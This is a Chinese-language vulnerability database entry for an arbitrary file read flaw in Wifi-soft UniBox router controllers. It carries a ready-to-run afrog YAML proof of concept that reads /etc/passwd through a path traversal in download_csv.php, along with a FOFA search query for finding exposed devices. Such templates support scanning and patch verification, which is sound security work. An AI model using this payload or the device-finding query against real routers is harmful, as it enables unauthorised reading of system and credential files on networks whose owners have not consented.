---
title: 'unibox-router-fileread: Unibox路由器任意文件读取漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: unibox router fileread
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/unibox-router-fileread.yaml
biupoc_url: https://poc.biu.life/ti/kRKE5h-RnsQN85Kgl24AZeydTKdAz_C582GDGHYMKYXFBXnokvuFkBVifcTIHhciuYyjLKPbPmQNf4jn7XfWf9LyHALPsp7AbVz4jiObnLD-V0BXbu6F
references:
- https://ddpoc.com/DVB-2025-9495.html
- https://www.ddpoc.com/DVB-2024-6265.html
- https://mrxn.net/jswz/unibox-network-checkstatus_ping-rce.html
- https://mrxn.net/jswz/unibox-authentication-test_userlogin-rce.html
- https://sahildhar.github.io/blogpost/Multiple-RCE-Vulnerabilties-in-Unibox-Controller-0.x-3.x/
- https://nvd.nist.gov/vuln/detail/CVE-2019-3496
- https://seclists.org/fulldisclosure/2019/Jan/23
---

# unibox-router-fileread: Unibox路由器任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/kRKE5h-RnsQN85Kgl24AZeydTKdAz_C582GDGHYMKYXFBXnokvuFkBVifcTIHhciuYyjLKPbPmQNf4jn7XfWf9LyHALPsp7AbVz4jiObnLD-V0BXbu6F) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：unibox router fileread
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Wifi-soft UniBox controller 路由器产品中存在任意文件读取漏洞fofa：body="Unibox" && body="Controller" || body="www.wifi-soft.com"

## PoC

```yaml
id: unibox-router-fileread
info:
  name: Unibox路由器任意文件读取漏洞
  author: avic123
  severity: high
  verified: true
  description: |
    Wifi-soft UniBox controller 路由器产品中存在任意文件读取漏洞
    fofa：body="Unibox" && body="Controller" || body="www.wifi-soft.com"
  reference:
    - https://mrxn.net/jswz/unibox-network-checkstatus_ping-rce.html
  tags: unibox,fileread
  created: 2025/08/26

set:
  hostname: request.url.host

rules:
  r0:
    request:
      method: GET
      path: /tools/download_csv.php?download_file=../../../etc/passwd
    expression: >-
      response.status == 200 && "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)

expression: r0()
```

独立文件：[`pocs/2025/2025_unibox-router-fileread-unibox路由器任意文件读取漏洞.yaml`](../../pocs/2025/2025_unibox-router-fileread-unibox路由器任意文件读取漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/unibox-router-fileread.yaml
- https://ddpoc.com/DVB-2025-9495.html
- https://www.ddpoc.com/DVB-2024-6265.html
- https://mrxn.net/jswz/unibox-network-checkstatus_ping-rce.html
- https://mrxn.net/jswz/unibox-authentication-test_userlogin-rce.html
- https://sahildhar.github.io/blogpost/Multiple-RCE-Vulnerabilties-in-Unibox-Controller-0.x-3.x/
- https://nvd.nist.gov/vuln/detail/CVE-2019-3496
- https://seclists.org/fulldisclosure/2019/Jan/23
